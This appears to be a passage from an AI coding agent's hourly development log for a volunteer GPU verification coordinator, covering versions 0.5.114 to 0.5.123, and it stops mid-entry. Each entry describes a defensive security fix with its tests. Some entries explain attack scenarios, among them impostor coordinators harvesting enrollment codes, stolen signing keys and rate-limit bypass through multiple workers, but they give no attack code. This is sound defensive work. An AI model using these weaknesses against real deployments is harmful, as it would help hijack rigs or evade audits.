- I broke the new code 12 ways on purpose (rule key always added, the oldest comparison used instead of the latest, full private detail kept in the copy, late comparisons dropped, every late event kept, names wiped from the copy, `compare` always lenient, never lenient, lenient about any text, skipping the number check, a fake `rule_names_checked`): **11 of 12 caught.** The 12th turned out to make no difference at all (the lenient path only runs when the older report has no names), so the code now uses that simpler form.
- Lint (ruff): the new test file is clean; the changed app files have no new findings.
- **Full suite on the working tree: 3,488 passed, 2 skipped** (the root-only test, as designed, and `test_release`'s "working tree has uncommitted changes" check, which skips until the commit). **On the committed tree, `tests/test_release.py`: 54 passed, 0 skipped**, so that check passes too.

**Honest limits:** the public live ledger (`GET /v1/ledger`) still doesn't show the rule; only signed reports and copies do. Checking a report signed by 0.5.114 needs 0.5.114 or newer code (older code builds it without the names and says "differs"). A report signed under 0.5.113 from 0.5.113 decisions won't re-check any more; that window was one hour and nothing has been published. The rule itself is unchanged.

**What you learned**
1. **A verdict without its rule is half a fact.** "Confirmed" only means something next to "confirmed under which rule". Last hour that pairing went into the private log; now it travels with the public numbers too.
2. **Add fields as "absent", not "empty".** Older reports had no `agree_rule`. If new code wrote `"agree_rule": null` on them, every old report's fingerprint would change and every old signature would stop checking out. Leaving the key out when there's nothing to say keeps old reports byte-identical.
3. **Redaction is a whitelist, not a blacklist.** The copy doesn't "remove the secret bits" of a detail; it throws the whole detail away and writes back only the one thing allowed (`[rule=name]`). Then nothing new can sneak through when someone adds more text to the private log later.
4. **Be lenient only where you have to, and say so.** A copy from before today can't have rule names, so the comparison forgives exactly that, nothing else, and prints `rule_names_checked: false` so a reader knows what wasn't checked.

## 2026-12-05 (UTC): the live ledger says which "do two answers agree?" rules are in force, and the operator sees the rule behind each checked row (0.5.115)

**Why this, this hour.** CI on the open PR is green, it has no merge conflicts, and `main` has nothing the drafts branch lacks. Every remaining unchecked item needs the rig or a decision from you. Last hour's entry ended with an honest limit: "the public live ledger (`GET /v1/ledger`) still doesn't show the rule." So this hour I looked at closing it, and found that closing it the obvious way would have opened a leak.

**Found (on 0.5.114, in-process).** The obvious fix is to put `agree_rule` on every ledger row, like the signed reports do. Before doing that I listed what the public ledger shows for each kind of result, after the settle delay:

```
exact      deterministic-recompute  exact        | report: confirmed  rule: -
tiebreak   schema-check             replicated   | report: confirmed  rule: collapse-whitespace-v1
llm        schema-check             replicated   | report: confirmed  rule: collapse-whitespace-v1
audit      schema-check             schema-only  | report: held       rule: collapse-whitespace-v1
challenge  schema-check             schema-only  | report: held       rule: collapse-whitespace-v1
unverified schema-check             schema-only  |                    rule: -
```

The `audit` and `challenge` rows (a re-check that disagreed, a failed hidden test: both **held**) look exactly like the `unverified` row (an AI answer nobody checked). That's on purpose: the live ledger shouldn't let a rig find out which of its results were disputed or were hidden tests. But only the held ones were *compared*, so only they would carry a rule name. A per-row name in public would have split them apart again.

**Shipped (`live-rule-v1`)**
- **Everyone sees the rules in force.** Every `GET /v1/ledger` reply now has `agree_rules`: `{"demo:sha256": "byte-exact-v1", "llm:generate": "collapse-whitespace-v1"}`. It's read from the code on every reply, so when the rule changes after the RX 470s are measured, the ledger says so by itself. It's the same for everyone, so it gives nothing away.
- **You see the rule per row.** With the operator token, each row settled by a comparison has `agree_rule`, the same value the signed report gives for it (a test checks every row matches). Rows never compared have no key at all, and older ledgers look exactly as before. One database query per page, not per row.
- **The public rows don't, on purpose.** The public reply now lists `live-rule-v1` in `public_rules` and `agree_rule` in `hidden_fields`, so a reader can see something is held back and why. Per-row names stay where they already were: signed reports and ledger copies, published per period, after the fact.

**Proof**
- 14 new tests in `tests/test_live_rule.py`; **9 fail on the old code**, the other 5 check things that must not change (public rows never get the key, older ledgers keep their exact rows). One test replays the finding above: a held row and a never-checked row show the same public fields, and only the operator's view tells them apart. One older test updated on purpose (`hidden_fields` now also lists `agree_rule`).
- I broke the new code 12 ways on purpose (rule names on public rows, none on operator rows, the oldest comparison instead of the latest, `null` instead of leaving the key out, `hidden_fields` or `public_rules` not updated, the rules hard-coded instead of read from the code, the wrong order, any later event counted instead of only comparisons, the rules list only for the operator, only the first row on a page looked up, every row given a rule): **11 of 12 caught at first.** The 12th (counting any later event on the job) slipped through because in the test ledger the last event on a job always happened to be a comparison; a new test adds later non-comparison events, and now it's caught.
- Lint (ruff): the new test file is clean; the changed app files have no new findings.
- **Full suite on the working tree: 3,502 passed, 2 skipped** (the root-only test, as designed, and `test_release`'s "working tree has uncommitted changes" check, which skips until the commit).

**Honest limits:** the rule itself is unchanged; it should only change with real numbers from the rig. The public still can't see per row which rule judged it until a period's report is published; that's the trade-off above, on purpose. Nothing here ran on a GPU.

**What you learned**
1. **Check what a new field reveals by what it's *missing* from.** A rule name only exists on rows that were compared. So adding it doesn't just say "which rule"; its absence says "never checked". Two rows that looked the same now wouldn't.
2. **Sometimes the right fix for a gap is to close half of it.** The public gets the part that's the same for everyone (which rules are in force); the private part (which row was judged how) goes to the operator now and to the public later, in the per-period report.
3. **Say what you hold back.** The public reply lists `agree_rule` under `hidden_fields`. Hiding something silently looks like a bug; hiding it out loud is a policy anyone can check.
4. **A test that passes for a lucky reason isn't proof.** One deliberate break survived because the test data happened to line up. Adding one realistic event afterwards made the test honest.

## 2026-12-05 (UTC): the public logbook page says which "do two answers agree?" rule judged each period (0.5.116)

**Why this, this hour.** CI on the open PR is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every remaining unchecked item needs the rig or a decision from you. The last three hours put the tolerance rule's name into the private log (0.5.113), the signed reports (0.5.114) and the live ledger (0.5.115). One public place was still blind to it: the logbook page at `/reports/`, which is what a visitor actually reads.

**Found (on 0.5.115).** `reports/index.json`, the file the page reads, listed each period's rigs, results, points and scoring version, nothing about rules. To learn which rule judged a period you had to download the signed report and count `agree_rule` fields by hand. When the rule changes after the RX 470s are measured, the page would have shown nothing at all.

**Shipped (`reports-rules-v1`)**
- **`publish_report add`** writes `agree_rules` for each period, taken from the signed report: each rule it names, how many results it judged, and what it means in plain words, e.g. `collapse-whitespace-v1`, 38 results, "equal after collapsing whitespace". A period where nothing was compared gets an empty list. It prints the same line when you publish.
- **A rule the code can't describe is refused.** If a report names a rule this copy of the code doesn't know (say, one added by a newer version), `add` says "update the code" instead of putting a name on the page that nobody can look up. `check` flags the same thing on something already published.
- **CI vouches for it like every other number.** `check` requires the field, refuses a malformed one (not sorted, a rule twice, a strange name, a count that isn't a whole number of at least 1, a meaning over 80 characters or with control codes) and re-derives the list from the signed report, so an edited count or a reworded meaning fails.
- **The page** shows "Answers compared under: collapse-whitespace-v1 (equal after collapsing whitespace), 38 results" in each period's card, built with `textContent` and only for names that look like real rule names, plus one new FAQ answer explaining what a rule is. Nothing else on the page changed; the homepage is untouched.

**Proof**
- 24 new tests in `tests/test_reports_rules.py`; **22 fail on the old code**. The 2 that pass on it: the repo's own (empty) logbook still checks out, and "the rules list left out" (the old code already refused an unexpected field, for a different reason).
- I broke the new code 12 ways on purpose (rules left out, meaning set to the rule's name, unchecked results counted, list unsorted, unknown rules let through in `add`, ignored in `check`, shape check always passing, extra keys allowed, zero or negative counts allowed, no length cap on the meaning, any text accepted as a rule name, the field made optional): **12 of 12 caught.**
- The page, in Chromium at 390 px and 1440 px, with a made-up index of three periods (one rule, two rules, none) plus one hostile entry whose "rule name" was an HTML tag with a script: the three lines read correctly, the hostile entry was dropped, no script ran, no sideways scroll.
- Site and accessibility checkers pass on every page. Lint (ruff): the new test file is clean; `publish_report.py` has the same 2 old findings as before, nothing new.
- **Full suite on the working tree: 3,526 passed, 2 skipped** (the root-only test, as designed, and `test_release`'s "working tree has uncommitted changes" check, which skips until the commit).

**Honest limits:** nothing is published yet, so this only shows once the first period goes up. An index entry written by 0.5.115's `add` would now count as incomplete; none exists. The rule itself is still the unmeasured guess; it should only change with real numbers from the rig. Nothing here ran on a GPU.

**What you learned**
1. **Follow a fact all the way to where people read it.** The rule name was recorded, signed and served, but the one page a visitor opens didn't show it. A fact that's only in a JSON file is, for most readers, not there.
2. **Show the meaning next to the name.** `collapse-whitespace-v1` means nothing to a visitor; "equal after collapsing whitespace" does. Because a name never changes meaning, the words can be checked against the code in CI.
3. **Refuse what you can't explain.** If the code doesn't know a rule, it can't say what it means, so it won't publish it. Better a clear "update first" than a mystery word on a public page.
4. **Every number on a public page needs a checker behind it.** The page shows what `index.json` says; CI makes sure `index.json` says what the signed report says. Add a field without that link and anyone with commit access could edit the page's story.

## 2026-12-05 (UTC): trust has to be earned again after a long gap (0.5.117)

**Why this, this hour.** CI on the open PR is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every remaining unchecked item needs the rig or a decision from you, so I went back to the threat model's list of planned fixes that need neither. Row #1 (lazy or fake AI answers) has had "weight by recent history instead of lifetime counts" on it since November.

**Found (on 0.5.116, in-process).** A rig passes its checks, goes silent for 400 days, then comes back. The coordinator still called it `established` and re-checked its next AI answer at the low base rate (25%), exactly like a rig checked yesterday:

```
before (0.5.116):  tier established, rate 0.25, policy audit-tier-v1, next result: unaudited
after  (0.5.117):  tier new,         rate 0.5,  policy audit-tier-v2, next result: pending re-check
```

A rig back after months away is the one most likely to have been sold, had its key copied, or had its model file swapped while nobody was watching. It shouldn't get the most relaxed treatment.

**Shipped (`audit-tier-v2`)**
- **Only recent checks count towards trust.** The ledger now counts, next to the lifetime number, how many checks a rig passed on results from the last `AUDIT_TRUST_DAYS` days (default 30). Only that recent number decides whether a rig is still `new`. It's measured against the coordinator's own clock, in the same query as before.
- **It's used everywhere a tier is used:** the re-check rate when a result arrives, hidden tests aimed at a tier, and the two optional switches that lean on tiers (`AUDITOR_PICK=trusted-first`, `TIEBREAK_DECIDES=established-only`).
- **Strikes still count forever.** Old good checks never wash out a failed hidden test or an outvote.
- **You can see why.** The operator trust view shows both counts, the window, and a plain sentence when a rig is `new` only because its checks are old. Rigs see none of it (a test checks the public pages).
- **Fully reversible.** `AUDIT_TRUST_DAYS=0` is the old rule exactly, and it's even called by the old name (`audit-tier-v1`), because a policy name never changes meaning. Added to `.env.example` and to the list of known setting names, so a typo of it stops the coordinator instead of being ignored.

**Proof**
- 10 new tests in `tests/test_trust_window.py`; **9 fail on the old code**. The 10th checks what must not change: a rig with recent checks stays `established`.
- 3 older tests in `tests/test_audit_policy.py` updated on purpose: the policy's name is now `audit-tier-v2` by default and the counts include the recent one.
- I broke the new code 13 ways on purpose (lifetime counts used anyway, the window's edge moved by one second, the window not passed to the ledger, the old name kept, the explanation dropped, the recent count missing for a rig with no results, `0` shown instead of "none", the default set to 0, a negative window accepted, the window measured from the wrong time, the recent count shown with the window off, no upper limit on the setting, strikes ignored when a recent count exists): **13 of 13 caught.**
- Lint (ruff): the new test file is clean; the changed app files have the same 9 old findings as before, nothing new.
- **Full suite on the working tree: 3,536 passed, 2 skipped** (the root-only test, as designed, and `test_release`'s "working tree has uncommitted changes" check, which skips until the commit).

**Honest limits:** 30 days is a first guess, like the other numbers in the audit policy; it should be tuned once real rigs are running. A rig doing only a handful of jobs a month will stay `new` and be checked about half the time, which costs other rigs a little compute. A cheater who stays honest until trusted and then cheats while still busy is not affected by this; the base rate still catches each fake with 25% chance. Nothing here ran on a GPU.

**What you learned**
1. **Trust should have a shelf life.** "Passed 5 checks" means something about the rig *as it was then*. Counting only recent checks means trust has to be kept up, not just earned once.
2. **Forgive slowly, forget good news faster than bad.** Good checks now expire after 30 days; strikes never do. Losing trust is cheap for an honest rig (it's just checked more); keeping a strike off the books would help a cheater.
3. **A setting of 0 should mean "the old way", by name too.** With `AUDIT_TRUST_DAYS=0` the coordinator reports `audit-tier-v1`, so anyone reading a trust report knows exactly which rule produced it.
4. **Test the edges, literally.** One test puts a check exactly 30 days old (counts) next to one 30 days and 1 second old (doesn't). Moving that edge by one second was one of the deliberate breaks, and it was caught.

## 2026-12-05 (UTC): a rig's first contact needs the key from you (0.5.118)

**Why this, this hour.** CI on the open PR is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every remaining unchecked item needs the rig or a decision from you, so I went back to the threat model's open risks that need neither. Row #9 (forged jobs) has said "first-contact pinning trusts the first answer" since November.

**Found (on 0.5.117, the real worker against a fake coordinator).** A rig with nothing pinned and no `--coordinator-key`, pointed at another machine (`https://coord.example.org`, or a LAN address with `--allow-plain-http`), did this:

```
First contact: pinned coordinator key 014f-29ea-0b64-fd3d in data/coordinator.pub. Check this fingerprint with the operator.
No queued jobs.
```

That key was the impostor's. Worse, before asking for work it had already sent the impostor its **one-time enrollment code**, which the impostor could then use on your real coordinator to enroll a rig under your volunteer's name.

**Shipped (`first-contact-v1`)**
- **Another machine, first run: the rig needs something from you.** Either the key (`--coordinator-key`, or `BNH_COORDINATOR_KEY` in its `.env`), or its short fingerprint (`--expect-fingerprint c2fd-5b3e-f154-38bc`, typed any way: capitals, no dashes, spaces), or an explicit `--trust-first-contact` for a test lab. With none of them it stops **before sending a single request** and says how to get the key.
- **A fingerprint has to match.** The served key is pinned only if its fingerprint is the one you read out. It must also agree with a key given alongside it, with an earlier pin, and, after a signed key rotation, with the new key.
- **Same computer, nothing changes.** `127.0.0.1`, `::1` and `localhost` still pin on first contact, so the Quick start and your two RX 470s in one box work as before.
- **You hand the key out with the code.** `python -m app.workers enroll --owner ...` now prints `BNH_COORDINATOR_KEY=...` and the fingerprint under the code (on stderr; the code alone still goes to stdout, so scripts that capture it are unaffected). It only reads the signing key if it exists, never makes one, and only shows the public half.

**Proof**
- 27 tests in `tests/test_first_contact.py`; **23 fail on the old code**. The 4 that pass on it check what must not change: a coordinator on this machine (by number and by name), a key given up front, and a pin beating a new key without a signed handover.
- I broke the new code 17 ways on purpose (every rig treated as local, the stop removed, the fingerprint check skipped in each of the four places it runs, short or non-hex fingerprints accepted, spaces and capitals not tidied, the trust flag ignored, the louder note dropped, the stop printed but not acted on, `enroll` not printing the key, ignoring `COORDINATOR_SIGNING_KEY_FILE`, or trying to read a key that isn't there): **16 of 17 caught**. The 17th (reading the key with "load or create" after already checking the file exists) changes nothing.
- **For real, over the network:** coordinator under uvicorn on `0.0.0.0`, worker pointed at this container's network address over plain http. No key: stopped, nothing pinned. Wrong fingerprint: stopped. Right fingerprint typed as `C2FD5B3EF15438BC`: pinned, enrolled, demo job accepted (`200`, 1 point). Next run with nothing extra: used the pin.
- Lint (ruff): the new test file is clean; the two changed files have the same 2 old import-order notes as before, nothing new.
- **Full suite on the working tree: 3,563 passed, 2 skipped** (the root-only test, as designed, and `test_release`'s "uncommitted changes" check, which skips until the commit).

**Honest limits:** a fingerprint is 64 bits. Making a key that matches a given one takes about 2^64 tries, far out of reach for a casual attacker, but pasting the full key is stronger still. On the coordinator's own machine, first contact is still trusted (another account on that machine could start a fake coordinator on the port first). Once a rig has a pin, nothing changed: a different key without a signed handover still stops it. Nothing here ran on a GPU.

**What you learned**
1. **"Trust on first use" is only as good as the first use.** Pinning stops a key from changing later, but it can't tell you whether the first key was right. That first moment needs something from outside: the key, or a fingerprint read out by a person.
2. **Check before you send secrets, not after.** The old worker asked for the key, then sent the enrollment code. The new one decides whether it trusts the server before anything secret leaves the rig.
3. **Make the safe path the easy path.** Requiring the key would just be annoying if you had to dig it up. Now `enroll` prints it next to the code, so you send one message with both.
4. **A fingerprint is a short, checkable name for a long key.** 16 characters you can read over the phone stand in for 64; the rig checks the long key against them itself.

## 2026-12-05 (UTC): the offline handover key goes to the rig with its code (0.5.119)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so I took the next planned fix on threat model row #9 (forged jobs): "give them the handover key too".

**Found (on 0.5.118, with the real worker, coordinator and key tools).** The offline handover key on your USB stick exists for one bad day: the coordinator's signing key gets stolen, and you move every rig to a new key with a handover the thief can't sign. But rigs only learned the handover key from the coordinator's announcement, and that announcement is signed with... the coordinator key. So I played it out:

```
enroll handed the rig: BNH_COORDINATOR_KEY only
rig's next run reached a look-alike server holding a copy of the key
rig pinned handover key: THIEF'S
your rescue rotation (signed with the real stick): REFUSED
thief's rotation to their own key: FOLLOWED
```

A rig that joins while the theft is still unnoticed ends up on the thief's side for good, exactly when the stick was supposed to save it.

**Shipped (`handover-handout-v1`)**
- **`enroll` hands out the handover key too.** Under the code and `BNH_COORDINATOR_KEY=...` it now prints `BNH_HANDOVER_KEY=...` and the key's fingerprint, whenever `COORDINATOR_HANDOVER_PUBLIC_KEY` is set. The rig pins it before it talks to any server, so a different announced key is ignored ("Keeping the pinned one; ask the operator").
- **Read the way the coordinator reads it.** `enroll` used to look only at the shell's environment; it now also reads `prototype/.env`, like the coordinator. (Side fix: a `COORDINATOR_SIGNING_KEY_FILE` kept in `.env` is now honoured by `enroll` too.)
- **Never hands out a bad key.** A value that isn't a public key, or one that is the coordinator's own current or retired signing key (the coordinator refuses to start with either), gets a plain explanation instead. With no key set, it tells you how to make one. The code is issued either way, and stdout is still only the code.
- **No worker change needed:** the worker already pinned a key given with `--handover-key` / `BNH_HANDOVER_KEY`.

**Proof**
- Same scenario on the new code: `enroll` handed out both keys, the rig kept **your** handover key, **followed** your rescue rotation and **refused** the thief's.
- 11 tests in `tests/test_handover_handout.py`; **10 fail on the old code**. The 11th checks what must stay true: nothing private from the stick is ever printed.
- I broke the new code 14 ways on purpose (handover lines dropped, `.env` not read in two different places, the signing-key check skipped, retired keys not checked, the current key not checked, the key printed in capitals, the fingerprint dropped, the "no key yet" advice changed, the coordinator lines returned early, the setting read without validation, output sent to stdout, and two more): **12 of 14 caught**. The other 2 change nothing you could see: one removed escaping from an error message that never echoes the bad value, the other was a no-op rewrite.
- **For real:** a fresh copy of `prototype/`, a handover key made with `make-handover-key`, its line put only in `.env`, then `python -m app.workers enroll --owner pat`: printed both keys; stdout was the 49-byte code alone.
- Lint (ruff): the new test file is clean; `app/workers.py` has the same 1 old import-order note as before.
- **Full suite on the committed tree: 3,575 passed, 1 skipped** (the root-only test, as designed). On the working tree before the commit: 3,574 passed, 2 skipped (the release check that needs a clean tree also skipped).

**Honest limits:** rigs enrolled before you made the key still learn it from the coordinator's announcement on their next run (fine as long as the signing key hasn't been stolen by then). A rig set up with only `--expect-fingerprint` (no keys pasted) also learns it that way. You still need to make the key: it's on your to-do list, "before rigs go online". Nothing here ran on a GPU.

**What you learned**
1. **A backup lock is only as good as how you learned which key opens it.** The stick protects rigs from a stolen coordinator key, but if rigs learn the stick's key *from* the coordinator key, a thief can swap it. Things meant for the bad day must arrive by a road the attacker doesn't control.
2. **Hand out everything at once.** One private message from you now carries the code, the coordinator key and the handover key. The fewer things a rig has to fetch from "the server" on its own, the fewer things an impostor can feed it.
3. **Tools should read settings the same way.** `enroll` and the coordinator looked in different places for the same settings. If they disagree, the key you hand out isn't the one the coordinator announces. Now both read `.env`, and a test checks they hand out the same key.
4. **Public keys are safe to share; private ones never leave.** Everything `enroll` prints is a public half. A test reads the stick's file and checks none of it ever appears in the output.

## 2026-12-05 (UTC): spelling variants of an owner label are pointed out (0.5.120)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so I took an open item from the threat model that needs neither: row #2 (one person, many rigs) has said "spelling variants (`bob`/`bobby`) aren't caught" since 0.5.79.

**Found (on 0.5.119, in-process).** Rigs with the same owner label never re-check each other. But a code for `bobby`, made next to two rigs of `bob`, came out without a word:

```
POST /v1/enrollments {"owner": "bobby"}   -> 200, nothing about bob
workers enroll --owner bobby              -> the code and "owner=bobby", nothing else
bobby's rig was handed the hidden re-run of bob's AI answer and "confirmed" it
```

If `bobby` is really Bob asking for a second code, he is now two people, and his rigs vouch for each other.

**Shipped (`owner-near-v1`)**
- **A hint when you make a code for a new label.** If it's close to a label you already used, you see which one, how many rigs it has, and why. On the CLI it's one plain sentence on stderr (stdout is still only the code, so scripts are unaffected); in the API reply it's `near_owners`, `near_notice` and `near_rule`.
- **What "close" means** (after letter case, `. _ -` and look-alikes are set aside): one starts with the other (`bob`/`bobby`, at least 3 letters), only doubled letters differ (`boby`/`bobby`), only a number at the end differs (`bob`/`bob2`), or one letter added, dropped, changed or swapped (`alice`/`alcie`, both at least 5 letters). `bob`/`rob` is not hinted.
- **`python -m app.workers near`** lists such pairs already in a ledger. It only reads, and prints names from older ledgers safely.
- **Never a refusal, and operator health is unchanged.** Two real people can have close names, and the README's own test setup splits one person as `owner-gpu0`/`owner-gpu1` on purpose. A label you've used before brings no hint, so a person's second rig doesn't repeat it.

**Proof**
- 38 tests in `tests/test_owner_near.py`; **37 fail on the old code**. The one that passes checks what must not change: operator health stays quiet.
- On the old code the "second person" test gets all the way through `bobby` confirming `bob`'s answer and fails only where it asks for the new list, so the problem is real, not staged.
- I broke the new code 17 ways on purpose (the rule always "not close", look-alikes hinted instead of refused, the hint repeated for a label already in use, the length limits lowered, swapped letters not counted, doubled letters squeezed after look-alike folding, a number at the end not dropped or only one digit dropped, more than 5 listed, the "more" count dropped, rig counts all zero, unsorted lists in two places, the hint sent to stdout or not printed, names printed without the safe printer): **17 of 17 caught.**
- A real CLI run on a fresh ledger: `bobby`, `alcie` and `owner-gpu1` each got the sentence; `bob`, `alice`, `owner-gpu0` and `carol` didn't; `near` listed the 3 pairs.
- Lint (ruff): the four changed app files have the same old findings as before, nothing new.
- **Full suite on the committed tree: 3,613 passed, 1 skipped** (the root-only test, as designed). On the working tree before the commit: 3,611 passed, 2 skipped (the release check that needs a clean tree also skipped).

**Honest limits:** it's a hint for the moment you hand out a code; if you hand it out anyway, `bobby` is still a second person. A person who gives a genuinely different name (`rob`) is not caught. Two real people with close names (`marta`/`maria`) get a hint they don't need. Nothing here ran on a GPU.

**What you learned**
1. **Refuse what is certainly wrong, point out what is probably wrong.** `b0b` next to `bob` is a typo or a trick, so it's refused. `bobby` next to `bob` might be a different person, so you're asked to look, not stopped.
2. **Put the warning where the decision happens.** The only moment a person can tell "same person?" is when they hand out the code. A warning on a health page a week later is much harder to act on.
3. **A hint that fires too often gets ignored.** That's why `bob`/`rob` isn't hinted (short names one letter apart are usually two people), and why a label you've already used never brings the hint again.
4. **Keep machine output clean.** Scripts read the code from stdout; people read the hint on stderr. Adding a message never breaks a script that only wanted the code.

## 2026-12-05 (UTC): one coordinator per ledger (0.5.121)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so I did another pass of the "code audit" item on something nobody had tried: **what if two coordinator programs serve the same ledger?** The code even said "run a single process (the prototype does)", but nothing made sure of it.

**Found (on 0.5.120, a real uvicorn server).** Several protections live in the running program's memory, not in the ledger: the request limit, the lock-out after 10 wrong tokens, the public counts taken once per 15 minutes, the model files each rig said it has, and the timer that releases held re-checks. Start uvicorn with `--workers 4` (a common "make it faster" flag) and there are four copies of each:

```
uvicorn app.main:app --workers 4 ...    then 200 wrong operator tokens:
  checked (403): 40    refused (429): 160      <- should be 10 checked
```

A second `uvicorn` on another port, or a background service plus a terminal run, does the same. A rig could also ask two processes in turn and see two different "batched" count readings in one window, which the batching exists to prevent.

**Shipped (`one-coordinator-v1`)**
- **A serving coordinator holds a lock** on `<ledger>.coordinator.lock` from start-up to shutdown. A second one on the same ledger stops right away: "another coordinator is already running on this ledger (process 25009, started ...). Run one coordinator per ledger: stop the other one first, or give this one its own DATABASE_PATH. With uvicorn, leave out --workers ...".
- **`--workers 4` now refuses as a whole:** uvicorn stops the entire server when one of its processes fails to start, with the reason in the log.
- **Nothing to clean up:** the operating system drops the lock when the program ends, even after a crash or `kill -9`.
- **Your tools are unaffected:** `workers enroll`, `incident`, backups, report signing open the ledger exactly as before.
- **Operator health** shows `one_coordinator: held`; the public `/health` doesn't mention it.
- **The lock file gets the same care as the other files next to the ledger:** a planted link, a pipe, or a file other users can change is refused; it's created owner-only; and only a note that looks exactly like `pid=123 since=...` is ever printed (a test plants terminal escape codes there).

**Proof**
- Same real runs after: `--workers 4` stopped with the message; a second `uvicorn` exited (code 3) naming the first one's process number while the first kept answering; one process: 200 wrong tokens, **10 checked**; after `kill -9` of the first, a new one started at once.
- 13 tests in `tests/test_one_coordinator.py`, two of them starting real uvicorn servers. **11 fail on the old code** (6 because a second coordinator started or the health field was missing, 5 because the lock module didn't exist); the other 2 check what must stay true (tools still open the ledger, the public page says nothing).
- I broke the new code 14 ways on purpose (shared lock instead of exclusive, no lock, not taken at start-up, not released at shutdown, no note, any note printed, links followed, file checks skipped, created readable by all, the lock file mixed up with the tools' lock, health always "held", the advice dropped from the message, a refused open not closed, `O_CLOEXEC` dropped): **13 of 14 caught**. The 14th changes nothing, because Python never hands newly opened files to child programs anyway.
- Lint (ruff): the new files are clean; `app/main.py` has the same 2 old notes as before.
- **Full suite on the committed tree: 3,626 passed, 1 skipped** (the root-only test, as designed). On the working tree before the commit: 3,625 passed, 2 skipped (the release check that needs a clean tree also skipped). Before this change: 3,612 passed, 2 skipped.

**Honest limits:** the lock works on one machine. Two coordinators on two machines sharing a network drive aren't stopped, Windows gets no lock, and `uvicorn --lifespan off` skips it (operator health says so in each case). A service manager told to restart on *every* exit would keep retrying and failing with the same message, which at least is loud. Nothing here ran on a GPU.

**What you learned**
1. **"Faster" flags can quietly weaken security.** `--workers 4` makes a web server handle more at once by running four copies. Anything a copy keeps in its own memory (like "this address has guessed wrong 10 times") is then counted four times over.
2. **Write down an assumption, then enforce it.** The code said "run one process". A comment doesn't stop anyone; a lock does, and the error message says exactly what to do.
3. **Let the operating system clean up.** The lock disappears by itself when the program dies, even on `kill -9`, so there's never a stale "it's still running" file you have to delete by hand.
4. **Refuse loudly at start, not quietly later.** It's much better for the second copy to stop with a clear sentence than to run for weeks with weaker limits nobody noticed.

## 2026-12-05 (UTC): one pool command at a time (0.5.122)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so I did another pass of the "code audit" item. Last hour was "two coordinators on one ledger"; this hour asked the same question of the **private stock of hidden tests**: what if two `challenge_pool` commands touch the pool file at once? That's an ordinary thing to happen once `issue` runs on a schedule and you `add` tests by hand.

**Found (on 0.5.121, real processes).** Every pool command reads the whole file, changes its own copy in memory, and writes the whole file back. Nothing stopped a second one in between. I started a fake coordinator that takes 1.5 s per reply, made a pool of 2 tests, and ran two `issue --count 2` plus one `add` of 5 tests at about the same moment, three times:

```
add:    "Added 5 test(s); 5 ready in the pool."     (all 3 runs)
after:  ready in pool: 0                            <- the 5 added tests were written away
sent:   2 a73f1c...   2 bd5c4e...                   <- each hidden test sent twice
issue:  FileNotFoundError ... pool.json.tmp         <- one run crashed with a traceback
```

Three separate problems: the same hidden test (and its answer) went out twice, tests you were told were added silently vanished, and both saves used one temporary file name, so one process moved the *other's* half-written file into place and then crashed.

**Shipped (`pool-lock-v1`)**
- **One changing command at a time.** `add`, `make-demo`, `stamp-model`, `issue`, `issue-leads` and `reclaim` hold an exclusive lock on `<pool>.lock` from reading the pool to their last write. A second one stops at once: "another challenge_pool command is using this pool file (process 2247, started ...). Wait for it to finish, then run this one again ... Nothing was changed."
- **`status` is never stopped:** it only reads, and the file is always swapped in whole.
- **Each save gets its own temporary file** (owner-only, deleted if the write fails), and `init` checks "already exists?" again under the lock.
- **Nothing to clean up:** the operating system drops the lock when the command ends, even after `kill -9`. `issue-leads` (which calls `issue` once per lead) takes it once.
- **The lock file is treated like the coordinator's:** owner-only; a planted link or a file others can change is refused without touching its target; only a note that looks exactly like `pid=123 since=...` is ever printed.

**Proof**
- Same three runs after: each test sent **once**, the `add` refused with the message (and worked when run again), no traceback, no stray files.
- 27 tests in `tests/test_pool_lock.py`. Most start the second command as a **real separate process at the exact moment** the first is waiting on the coordinator, or between its read and its write, so the race isn't left to luck. **24 fail on the old code**; the other 3 check what must stay true (`status` reads during a run, the lock is free after a refused `issue`, a missing pool gets the usual message).
- I broke the new code 20 ways on purpose (shared lock instead of exclusive, no lock, each command left unlocked in turn, `init` unlocked, the old shared temp name, temp not cleaned up, nesting not counted, any note printed, links followed, file checks skipped, lock file open to all, no note, never released, the refusal not caught (traceback), a lock file left beside a missing pool, saves unlocked): **20 of 20 caught**. Three of those were missed at first (`add`, `stamp-model` and `init` unlocked still looked fine, because the save itself was locked), so I added tests that slip a second command between the read and the write.
- Lint (ruff): clean on the new and changed files.
- **Full suite on the committed tree: 3,653 passed, 1 skipped** (the root-only test, as designed). On the working tree before the commit: 3,652 passed, 2 skipped (the release check that needs a clean tree also skipped). Before this change: 3,625 passed.

**Honest limits:** the lock works on one machine. No lock on Windows, and not for a pool kept on a network drive. Something that edits the pool file without this tool (a text editor, your own script) isn't stopped. A scheduled `issue` that collides with one you're running skips that turn (exit 2) instead of waiting. Nothing here ran on a GPU.

**What you learned**
1. **"Read, change, write back" needs a turn-taking rule.** If two programs both read the same file, change their own copy and save, the second save wipes out the first one's change. This is called a *lost update*, and it's why the 5 added tests vanished.
2. **The worst bugs report success.** `add` said "Added 5 test(s)". Nothing looked wrong until you counted. That's why the fix stops the second command *loudly* instead of letting both "succeed".
3. **Temporary files need unique names.** Writing to a temporary file and then swapping it in is the right way to save safely, but only if no one else uses the same temporary name at the same time.
4. **Test the timing on purpose.** Races happen "sometimes". The tests don't wait for luck: they start the second command at the exact moment the first one is in the middle, every time.

## 2026-12-05 (UTC): one key rotation at a time, never while the coordinator runs (0.5.123)

**Why this, this hour.** The open PR's CI is green, it merges cleanly, and `main` has nothing the drafts branch lacks. Every unchecked task still needs the rig or a decision from you, so this is another pass of the "code audit" item. Last hour's bug was two programs saving the same file at once. So I looked for the other files the tools read, change and save in place. The most important one is the **coordinator's signing key and its handover history** (`python -m app.key_rotation rotate`), and next to it the **pinned key on each rig**.

**Found (on 0.5.122, real processes).**

```
coordinator serving 14df-e02f...
